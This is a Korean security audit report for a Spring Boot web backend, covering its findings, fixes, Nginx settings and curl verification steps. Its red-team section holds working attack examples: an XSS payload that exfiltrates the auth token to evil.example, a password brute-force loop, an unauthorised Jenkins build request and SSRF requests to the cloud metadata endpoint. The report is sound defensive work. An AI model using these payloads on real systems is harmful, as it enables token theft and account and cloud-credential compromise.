# 보안 점검 결과 (2026-12)

5개 계층 18개 항목을 기준으로 백엔드(`ECO_TVY_Dashboard`)를 점검하고, 코드로 막을 수 있는 것은 이번 변경에 반영했다.
인프라(Nginx·망 분리)처럼 저장소 밖에서 설정해야 하는 것은 [3-B. 인프라 설정](#3-b-인프라-설정-저장소-밖)에 설정 예시를 두었다.

**점검 대상의 실제 구성** (점검 템플릿의 가정과 다른 부분)

| 항목 | 실제 |
|---|---|
| 스택 | Spring Boot 3.5.16, Spring Security 6.5, JPA + MariaDB, Redis, S3, FastAPI(AI), Vue 3 |
| 인증 | JWT를 **`Authorization: Bearer` 헤더**로 전송, 프론트엔드는 **localStorage**에 보관 (쿠키 아님). Access Token만 있고(30분) Refresh Token 없음 |
| 배포 | 저장소에 Nginx·Docker 설정 없음 → 리버스 프록시·망 분리는 권고로 정리 |

---

## 1. 발견된 취약점 요약

위험도: **상** 바로 악용 가능·영향 큼 / **중** 조건이 필요하거나 영향 제한 / **하** 심층 방어

| # | 체크리스트 | 발견 내용 | 위험도 | 조치 |
|---|---|---|---|---|
| 1 | [1] HTTPS 강제 | 앱에 HTTPS 강제·HSTS 없음 | 중 | ✅ HSTS 헤더, `REQUIRE_HTTPS=true`로 리다이렉트. TLS 종료는 Nginx(3-B) |
| 2 | [1] 망 분리 | 저장소 범위 밖 | — | 📋 권고(3-B) |
| 3 | [1] Rate Limiting | 요청 횟수 제한 없음 → 로그인 대입·가입 스팸·분류 API(S3+AI 비용) 남용 가능 | **상** | ✅ `RateLimitFilter`(IP 단위, Redis 공유) |
| 4 | [1] Actuator 은닉 | 노출 설정을 명시하지 않아 기본값에 의존, 헬스 상세 노출 여부 미정 | 하 | ✅ `health`만 노출, 상세 숨김 (+ 메일 미설정 시 health가 DOWN이 되던 문제 수정) |
| 5 | [2] Brute-Force | 로그인 실패 횟수 제한 없음 | **상** | ✅ 계정 단위 5회 실패 → 15분 잠금(429/8001) + IP 단위 분당 10회 |
| 6 | [2] JWT 저장 위치 | 토큰이 localStorage → XSS가 하나라도 생기면 토큰 탈취 | 중 | 📋 권고 (HttpOnly 쿠키 전환은 프론트·CORS·CSRF 동시 변경 필요) — 대신 CSP·업로드 XSS 차단으로 XSS 가능성 축소 |
| 7 | [2] 서명 검증·Refresh 회전 | 서명 검증 정상(jjwt `parseClaimsJws`, `alg:none` 거부, 키는 환경변수). Refresh Token 없음 | 하 | 📋 권고 (Refresh 도입 시 회전·재사용 탐지) |
| 8 | [3] BOLA/IDOR | `/api/history/{id}`·신고 API는 소유자 확인 후 404로 응답 | — | 문제 없음 |
| 9 | [3] BFLA | **`/jenkins/**`(Job 생성·삭제·빌드 실행)를 로그인한 일반 사용자 누구나 호출 가능** | **상** | ✅ ADMIN 전용 + DB 권한 재확인 |
| 10 | [3] 경로 정규화 우회 | `StrictHttpFirewall` 기본 동작(`..`·`;`·인코딩된 `/` 거절) 확인. 새 필터는 `//`·끝 `/` 정규화 후 비교 | 하 | ✅ |
| 11 | [4] SQL Injection·정렬 | 문자열로 조립한 쿼리·native query 없음, 사용자 지정 정렬 없음 | — | 문제 없음 |
| 12 | [4] Mass Assignment | 모든 API가 전용 DTO 사용, 엔티티를 `@RequestBody`로 받지 않음 | — | 문제 없음 |
| 13 | [4] XSS·CSP | API 응답에 CSP·Referrer-Policy 없음. 업로드 파일로 저장형 XSS 가능(#14) | 중 | ✅ CSP·Referrer-Policy·Permissions-Policy. 프론트 페이지 CSP는 3-B |
| 14 | [4] 파일 업로드 | **확장자·Content-Type을 클라이언트 값 그대로 S3에 저장** → `evil.html`(text/html)을 올리면 서명 URL로 열 때 스크립트 실행. 이미지 여부 검사 없음, 해상도 제한 없음(압축 폭탄) | **상** | ✅ 매직 바이트·헤더 해상도 검사, 키·확장자·Content-Type은 서버가 결정 |
| 15 | [5] SSRF | 관리자가 등록한 모델 서버 URL로 서버가 직접 요청 → `http://169.254.169.254`(클라우드 메타데이터·IAM 자격 증명) 등록 가능 | 중 (관리자 권한 필요) | ✅ 링크 로컬·메타데이터·와일드카드 차단, 허용 목록, 호출 직전 재검사, 리다이렉트 미추적 |
| 16 | [5] 오픈소스 CVE | OSV 조회 결과 런타임 라이브러리 182개 중 **34개에 알려진 취약점** | **상** | ✅ 미사용 라이브러리 제거·Boot 3.5.16·패치 버전 고정 → **149개 중 2개, 둘 다 해당 기능 미사용** |
| 17 | [5] 에러 스택 트레이스 | 처리되지 않은 예외가 로그 없이 500. 일부 4xx(본문 형식 오류·파라미터 누락·업로드 크기 초과)도 500. Jenkins 오류 메시지에 내부 예외 문구 포함 | 중 | ✅ 상태 코드 정리, 원인은 로그에만, `server.error.include-*=never` |
| 18 | [5] 로그 민감정보 | 관리자 생성·부트스트랩 로그에 이메일 원문, `show_sql=true` | 하 | ✅ `LogMasking.email`, SQL 로그 기본 꺼짐 |

**함께 고친 기능 문제** (보안 점검 중 발견)
- 사진 분류가 S3 업로드·AI 호출(수 초) 동안 DB 트랜잭션을 붙잡고 있었음 → 외부 호출을 트랜잭션 밖으로, DB 실패 시 업로드한 사진 삭제(보상)
- AI 서버 장애·이상 응답이 모두 500 → 503(9000)/502(9001)로 구분, 시간 제한·재시도·커넥션 풀
- 근처 배출 장소 조회가 요청마다 **전체 테이블**을 읽음 → 위·경도 범위 쿼리 + 인덱스
- Redis `KEYS`(전체 키를 훑는 동안 Redis 정지) → `SCAN`
- 통계 API 신설: `GET /api/history/stats` (DB `GROUP BY` 집계)

---

## 2. 공격 시나리오 (Red Team)

아래 요청은 **변경 전** 코드에서 성공하던 것들이다. `$T`는 일반 사용자 토큰.

### 2-1. 일반 사용자가 Jenkins Job 삭제·빌드 실행 (#9, BFLA)
```http
POST /jenkins/jobs/deploy-prod/build HTTP/1.1
Host: api.ecotvy.example
Authorization: Bearer <일반 사용자 토큰>
```
→ 변경 전 `200`. 회원가입만 하면 CI/CD 파이프라인을 실행·삭제할 수 있었다.

### 2-2. 이미지로 위장한 HTML 업로드 → 저장형 XSS (#14)
```bash
printf '<script>fetch("https://evil.example/?t="+localStorage.getItem("ecotvy-auth"))</script>' > x.html
curl -H "Authorization: Bearer $T" -F "image=@x.html;type=text/html" https://api.ecotvy.example/api/waste/classify
```
→ 변경 전: S3에 `waste/1/<uuid>.html`, `Content-Type: text/html`로 저장. 응답의 서명 URL을 다른 사람(관리자 검수 화면 등)이 열면
버킷 도메인에서 스크립트가 실행된다. 이미지 검사는 3MB 넘는 파일에만 일부 있었다.

### 2-3. 압축 폭탄 (#14)
50KB짜리 PNG의 헤더에 30000×30000을 기록해 올리면 축소 단계에서 약 3.6GB를 할당 → 서버 OOM.

### 2-4. 로그인 무차별 대입 (#3, #5)
```bash
while read pw; do
  curl -s -X POST https://api.ecotvy.example/api/users/login \
    -H 'Content-Type: application/json' -d "{\"email\":\"admin@ecotvy.example\",\"password\":\"$pw\"}"
done < rockyou.txt
```
→ 변경 전 제한 없음. `X-Forwarded-For`를 바꿔 IP 제한을 피하는 변형도 함께 고려했다.

### 2-5. SSRF로 클라우드 자격 증명 탈취 (#15)
관리자 계정이 탈취된 상황(피싱·재사용 비밀번호)에서:
```http
POST /api/admin/ai-models
Authorization: Bearer <관리자 토큰>
Content-Type: application/json

{"version":"x1","modelUrl":"http://169.254.169.254/latest/meta-data/iam/security-credentials/ecotvy-role#"}
```
→ 변경 전 등록 성공. 활성화·헬스 체크 시 서버가 메타데이터 서버에 요청한다. 응답 본문이 직접 돌아오지 않아도
`[::ffff:169.254.169.254]`·`metadata.google.internal.` 같은 우회 표기, 내부 포트 스캔(응답 시간 차이)에 쓰일 수 있다.

### 2-6. 의존성 취약점 (#16)
변경 전 Tomcat 10.1.42·Spring 6.2.8·Netty·Jackson 등에 알려진 취약점(요청 처리 DoS, 경로 처리 등)이 남아 있었다.
쓰지 않는 Thymeleaf·POI·OpenPDF·MyBatis·Batch·ZXing 등도 함께 배포되어 공격 표면을 넓혔다.

---

## 3. 방어 코드 (Blue Team)

### 3-A. 코드 변경

| 항목 | 위치 | 요지 |
|---|---|---|
| 요청 횟수 제한 | [`RateLimitFilter`](../ecotvy-api/src/main/java/com/ecotvy/infrastructure/security/RateLimitFilter.java) | 로그인 10/분, 가입 5/10분, 재설정 요청 5/10분·확인 10/10분, 분류 20/분, 전체 300/분 (IP 단위). 429 + `Retry-After`. IP는 `getRemoteAddr()`만 신뢰 |
| 카운터 | [`CounterPort`](../ecotvy-application/src/main/java/com/ecotvy/application/port/out/CounterPort.java) / [`RedisCounterAdapter`](../ecotvy-adapter-redis/src/main/java/com/ecotvy/adapter/out/redis/RedisCounterAdapter.java) | `INCR`+`PEXPIRE`를 Lua로 원자 실행(만료 없는 키 → 영구 잠금 방지). Redis 장애 시 fail-open |
| 로그인 잠금 | [`UserManagementService.login`](../ecotvy-application/src/main/java/com/ecotvy/application/service/UserManagementService.java) | 이메일(소문자) 단위 5회 실패 → 15분 잠금, 잠긴 동안 비밀번호 확인 안 함, 성공 시 초기화. 없는 계정도 같은 응답·비슷한 응답 시간(더미 해시 비교) |
| 권한 | [`SecurityConfig`](../ecotvy-api/src/main/java/com/ecotvy/infrastructure/config/SecurityConfig.java), [`JwtAuthenticationFilter`](../ecotvy-api/src/main/java/com/ecotvy/infrastructure/security/JwtAuthenticationFilter.java) | `/jenkins/**` ADMIN, `/api/admin/**`와 함께 토큰 대신 DB의 현재 권한으로 판단 |
| 보안 헤더 | `SecurityConfig` | CSP `default-src 'self'; … frame-ancestors 'none'`, `Referrer-Policy: no-referrer`, `Permissions-Policy`, HSTS 1년(HTTPS 요청에만), nosniff·DENY(기본값) |
| 업로드 | [`ImageInspector`](../ecotvy-application/src/main/java/com/ecotvy/application/image/ImageInspector.java), [`ImageFormat`](../ecotvy-application/src/main/java/com/ecotvy/application/image/ImageFormat.java), [`S3ImageStorageAdapter.uploadImage`](../ecotvy-adapter-s3/src/main/java/com/ecotvy/adapter/out/s3/S3ImageStorageAdapter.java) | 매직 바이트로 JPEG/PNG/GIF/WEBP만, 헤더만 읽어 8000px·4천만 화소 상한, 10MB. 키 `waste/{userId}/{UUID}{형식 확장자}`, Content-Type도 형식에서 결정 |
| 분류 흐름 | [`ClassifyWasteService`](../ecotvy-application/src/main/java/com/ecotvy/application/service/ClassifyWasteService.java) | 검증 → AI → S3 → 짧은 트랜잭션(실패 시 S3 삭제). AI 응답 검증(알 수 없는 종류·신뢰도 범위 밖 → 502) |
| AI 연동 | [`AIClassificationAdapter`](../ecotvy-adapter-ai/src/main/java/com/ecotvy/adapter/out/ai/AIClassificationAdapter.java), [`WebClientConfig`](../ecotvy-adapter-ai/src/main/java/com/ecotvy/adapter/out/ai/WebClientConfig.java) | 연결 1s·응답 1.5s, 풀 50, 연결 실패·시간 초과·502~504만 2회 재시도, 리다이렉트 미추적 |
| SSRF | [`ModelServerUrlPolicy`](../ecotvy-application/src/main/java/com/ecotvy/application/service/ModelServerUrlPolicy.java) | 등록 시·호출 직전 검사. 링크 로컬(169.254/16, fe80::/10)·0.0.0.0·멀티캐스트·IPv4-mapped·메타데이터 호스트 차단, DNS 결과 IP 전부 검사, `AI_MODEL_ALLOWED_HOSTS` 허용 목록 |
| 오류 응답 | [`GlobalExceptionHandler`](../ecotvy-api/src/main/java/com/ecotvy/adapter/in/web/handler/GlobalExceptionHandler.java) | 8000/8001→429, 5001→413, 9000·5003→503, 9001→502, 형식 오류·누락→400, 없는 경로→404. 처리 안 된 예외는 로그에만 원인 |
| 로그 | [`LogMasking`](../ecotvy-common/src/main/java/com/ecotvy/common/util/LogMasking.java) | `ex*****@gmail.com` |
| 의존성 | [`build.gradle`](../build.gradle), [`ecotvy-api/build.gradle`](../ecotvy-api/build.gradle) | Boot 3.5.16, Tomcat 10.1.62·Jackson 2.21.9·Netty 4.1.141·commons-lang3 3.22.0·log4j 2.25.6 고정, 미사용 라이브러리 10종 제거 |

주요 설정 (`application.properties`, 값은 `.env.example` 참고):
```properties
server.forward-headers-strategy=${FORWARD_HEADERS_STRATEGY:none}   # 프록시 뒤에서만 native
server.error.include-stacktrace=never
server.error.include-message=never
management.endpoints.web.exposure.include=health
management.endpoint.health.show-details=never
springdoc.api-docs.enabled=${API_DOCS_ENABLED:false}
security.require-https=${REQUIRE_HTTPS:false}
security.login.max-failures=${LOGIN_MAX_FAILURES:5}
security.login.lock-duration=${LOGIN_LOCK_DURATION:15m}
security.rate-limit.global-per-minute=${RATE_LIMIT_GLOBAL_PER_MINUTE:300}
ai.model.allowed-hosts=${AI_MODEL_ALLOWED_HOSTS:}
spring.jpa.properties.hibernate.show_sql=${JPA_SHOW_SQL:false}
spring.servlet.multipart.max-file-size=10MB
```

**알려진 한계**
- 로그인 잠금은 계정 단위라 공격자가 남의 계정을 일부러 잠글 수 있다(최대 15분). 잠긴 사용자는 비밀번호 재설정으로 복구할 수 있다.
  IP 제한과 함께 쓰며, 문제가 되면 잠금 대신 CAPTCHA로 바꾼다.
- Redis 장애 시 요청 제한·로그인 잠금이 꺼진다(fail-open). 서비스가 멈추는 것보다 낫다고 판단했으며 경고 로그가 남는다.
- SSRF 검사와 실제 연결 사이에 DNS 응답을 바꾸는 DNS rebinding은 완전히 막지 못한다 → 운영은 허용 목록 + 보안 그룹 egress 제한.
- `spring-webmvc`·`spring-webflux` 6.2.19 두 라이브러리에 남은 OSV 항목(GHSA-9qf2-26p9-2q2q, GHSA-j9f9-w8pj-32f8, GHSA-pc63-qcmh-9cmg)은
  7.0.9에서만 수정됐고, 해당 기능(RouterFunction·SSE·XsltView·WebFlux 서버)을 쓰지 않는다. Boot 4 전환 시 해소.
- DB 인덱스 2개(`idx_classifications_user_created`, `idx_disposal_points_lat_lng`)는 `ddl-auto=update`에서 자동 생성된다.
  운영(`validate`)에서는 직접 만든다:
  ```sql
  CREATE INDEX idx_classifications_user_created ON classifications (user_id, CREATE_DT);
  CREATE INDEX idx_disposal_points_lat_lng ON disposal_points (latitude, longitude);
  ```

### 3-B. 인프라 설정 (저장소 밖)

**Nginx (TLS 종료·리다이렉트·1차 요청 제한·프론트엔드 CSP)** — 백엔드는 `FORWARD_HEADERS_STRATEGY=native`로 실행
```nginx
limit_req_zone $binary_remote_addr zone=api:10m rate=10r/s;

server {
    listen 80;
    server_name ecotvy.example api.ecotvy.example;
    return 301 https://$host$request_uri;                  # [1] HTTPS 강제
}

# API
server {
    listen 443 ssl http2;
    server_name api.ecotvy.example;
    ssl_certificate     /etc/letsencrypt/live/ecotvy.example/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/ecotvy.example/privkey.pem;
    ssl_protocols TLSv1.2 TLSv1.3;

    client_max_body_size 12m;                              # 업로드 상한 (앱 12MB와 맞춤)
    limit_req zone=api burst=40 nodelay;                   # [1] 1차 방어 (앱 RateLimitFilter가 2차)

    location /actuator/ { allow 10.0.0.0/8; deny all; proxy_pass http://app:8083; }   # [1] 내부에서만
    location /swagger-ui { deny all; }
    location /v3/api-docs { deny all; }

    location / {
        proxy_pass http://app:8083;
        proxy_set_header Host $host;
        proxy_set_header X-Forwarded-For $remote_addr;     # 클라이언트가 보낸 값은 덮어씀 (위조 방지)
        proxy_set_header X-Forwarded-Proto $scheme;
    }
}

# 프론트엔드 (Vue 빌드 결과)
server {
    listen 443 ssl http2;
    server_name ecotvy.example;
    root /usr/share/nginx/html;
    # [4] XSS: 토큰이 localStorage에 있으므로 가장 중요한 방어선. 외부 스크립트는 카카오 지도·우편번호만 허용
    add_header Content-Security-Policy "default-src 'self'; script-src 'self' https://dapi.kakao.com https://t1.daumcdn.net; style-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net; font-src 'self' https://cdn.jsdelivr.net; img-src 'self' data: blob: https://*.amazonaws.com https://*.daumcdn.net https://*.kakao.com; connect-src 'self' https://api.ecotvy.example; frame-src https://*.daum.net https://*.kakao.com; object-src 'none'; base-uri 'self'; frame-ancestors 'none'" always;
    add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;
    add_header X-Content-Type-Options nosniff always;
    add_header Referrer-Policy strict-origin-when-cross-origin always;
    location / { try_files $uri $uri/ /index.html; }
}
```
> 카카오 SDK가 추가 도메인을 동적으로 불러올 수 있으므로, 처음에는 `Content-Security-Policy-Report-Only`로 배포해 브라우저 콘솔의 위반 보고를 확인한 뒤 적용한다.

**[1] 망 분리 권고**
- Public 서브넷: 로드밸런서/Nginx만. Private 서브넷: Spring Boot, MariaDB, Redis, FastAPI.
- 보안 그룹: DB(3306)·Redis(6379)는 앱 서버에서만, FastAPI(8000)는 앱 서버에서만, 앱(8083)은 Nginx에서만.
- 앱 서버 egress: S3(VPC 엔드포인트), SMTP, FastAPI만 허용 → SSRF·유출 경로 차단. EC2는 IMDSv2 강제(`HttpTokens=required`, hop limit 1).
- Redis는 `requirepass`(→ `REDIS_PASSWORD`)와 `rename-command FLUSHALL ""`.
- S3 버킷: 퍼블릭 액세스 차단 유지(이미 서명 URL만 사용), 앱 IAM 역할은 `waste/*`·`training/*`에 Put/Get/Delete만.

**[2] 쿠키 기반 JWT·Refresh Token 회전 (다음 단계 권고)**
1. 로그인 응답에서 Access Token(15분)은 본문, Refresh Token은 `Set-Cookie: rt=…; HttpOnly; Secure; SameSite=Strict; Path=/api/auth/refresh`.
2. Refresh Token은 무작위 값의 해시를 Redis에 `{userId, family}`로 저장, `/api/auth/refresh` 호출 시 **새 토큰 발급 + 기존 토큰 폐기**.
3. 이미 폐기된 토큰이 다시 오면 탈취로 보고 같은 family 전체 폐기 → 재로그인.
4. Access Token은 메모리(Pinia state)에만 두고 localStorage 저장 중단.
5. 쿠키를 쓰는 경로가 생기므로 그 경로는 CORS `allowCredentials=true` + 정확한 Origin 목록, `SameSite=Strict`로 CSRF 방어.

---

## 4. 검증 방법

### JUnit (DB 불필요, `./gradlew test`)
| 테스트 | 검증 내용 |
|---|---|
| [`RateLimitFilterTest`](../ecotvy-api/src/test/java/com/ecotvy/infrastructure/security/RateLimitFilterTest.java) | 11번째 로그인 429·`Retry-After`·8000, 다른 IP 무관, `//`·끝 `/` 변형 우회 불가, `X-Forwarded-For` 위조 우회 불가, 전역 한도, 카운터 장애 시 통과, OPTIONS 미집계 |
| [`LoginLockoutTest`](../ecotvy-application/src/test/java/com/ecotvy/application/service/LoginLockoutTest.java) | 5회 실패 → 8001, 잠긴 동안 맞는 비밀번호도 거절, 대소문자 변형도 같은 계정, 성공 시 초기화, 없는 계정 같은 오류 |
| [`ImageInspectorTest`](../ecotvy-application/src/test/java/com/ecotvy/application/image/ImageInspectorTest.java) | JPEG/PNG/GIF 판별, HTML·SVG 거절, 시그니처만 맞는 깨진 파일 거절, 크기·해상도 상한, WEBP 헤더 |
| [`ModelServerUrlPolicyTest`](../ecotvy-application/src/test/java/com/ecotvy/application/service/ModelServerUrlPolicyTest.java) | 메타데이터 IP·IPv4-mapped·fe80::·0.0.0.0·메타데이터 호스트(끝 점 포함)·사용자 정보·쿼리·ftp/file/gopher 거절, 허용 목록 |
| [`ClassifyWasteServiceTest`](../ecotvy-application/src/test/java/com/ecotvy/application/service/ClassifyWasteServiceTest.java) | 판별한 형식으로 저장, 이미지 아니면 AI·S3 미호출, AI 이상 응답 9001·저장 안 함, AI 장애 9000, DB 실패 시 S3 삭제 |

### curl (실제 기동 상태에서 확인한 결과)
MariaDB·Redis·S3Mock·FastAPI를 Docker/로컬로 띄우고 `./gradlew :ecotvy-api:bootRun`으로 확인했다.

```bash
B=http://localhost:8083
T=$(curl -s -X POST $B/api/users/login -H 'Content-Type: application/json' \
      -d '{"email":"user@example.com","password":"..."}' | jq -r .data.accessToken)

# [9] BFLA: 일반 사용자 → 403 / 2001
curl -s -w ' %{http_code}\n' $B/jenkins/health -H "Authorization: Bearer $T"

# [14] HTML을 image/jpeg로 위장 → 400 / 5002
printf '<html><script>alert(1)</script></html>' > fake.jpg
curl -s -w ' %{http_code}\n' $B/api/waste/classify -H "Authorization: Bearer $T" -F "image=@fake.jpg;type=image/jpeg"

# [14] 진짜 PNG를 evil.html / text/html로 → 200, 저장 키 *.png, S3 Content-Type: image/png
curl -s $B/api/waste/classify -H "Authorization: Bearer $T" -F "image=@photo.png;type=text/html;filename=evil.html"

# [5] 같은 계정 5회 실패 → 5번째부터 429 / 8001, 맞는 비밀번호도 거절
for i in 1 2 3 4 5 6; do curl -s -o /dev/null -w '%{http_code} ' -X POST $B/api/users/login \
  -H 'Content-Type: application/json' -d '{"email":"victim@example.com","password":"wrong"}'; done

# [3] 같은 IP 11번째 로그인 → 429, Retry-After, 8000 (X-Forwarded-For를 바꿔도 동일)
curl -s -D - -o /dev/null -X POST $B/api/users/login -H 'X-Forwarded-For: 1.2.3.4' \
  -H 'Content-Type: application/json' -d '{"email":"x@example.com","password":"x"}' | grep -iE '^HTTP|retry-after'

# [13] 보안 헤더
curl -s -D - -o /dev/null $B/api/users/me -H "Authorization: Bearer $T" \
  | grep -iE 'content-security|referrer-policy|permissions-policy|x-content-type|x-frame'

# [4] Actuator: health만 {"status":"UP"}, env 401, heapdump 404 / Swagger 기본 꺼짐(404)
curl -s $B/actuator/health; curl -s -o /dev/null -w ' %{http_code}' $B/actuator/env

# [15] SSRF (관리자 토큰 $A): 메타데이터 400, localhost 모델 서버는 200
curl -s -X POST $B/api/admin/ai-models -H "Authorization: Bearer $A" -H 'Content-Type: application/json' \
  -d '{"version":"x1","modelUrl":"http://[::ffff:169.254.169.254]","description":"t"}'

# AI 서버 중지 상태 → 503 / 9000 (재시도 포함 약 0.8초)
curl -s -w ' %{http_code}\n' $B/api/waste/classify -H "Authorization: Bearer $T" -F "image=@photo.png"

# 통계
curl -s $B/api/history/stats -H "Authorization: Bearer $T" | jq .data
```

실행 결과(요약): Jenkins 403·2001 / 위장 HTML 400·5002 / `evil.html` PNG → `waste/1/<uuid>.png`, `image/png`, `inline` /
로그인 4회 2004 후 5번째 8001·429, 잠긴 동안 정답도 429 / IP 11번째 429·`Retry-After: 57`·8000 (`X-Forwarded-For` 무시) /
CSP·Referrer·Permissions·nosniff·DENY 확인 / health `UP`, env 401, heapdump 404, api-docs 404 /
메타데이터 URL 3종 400, localhost 200 / AI 중지 503·9000 / 근처 배출 장소: 0.5km는 포함, 50km는 제외 / 통계 12개월·종류별 집계.

### 의존성 CVE 재점검
```bash
./gradlew :ecotvy-api:dependencies --configuration runtimeClasspath   # 목록 추출 후 https://osv.dev 배치 조회
```
Dependabot 또는 OWASP Dependency-Check를 CI에 붙여 정기 점검하는 것을 권장한다.
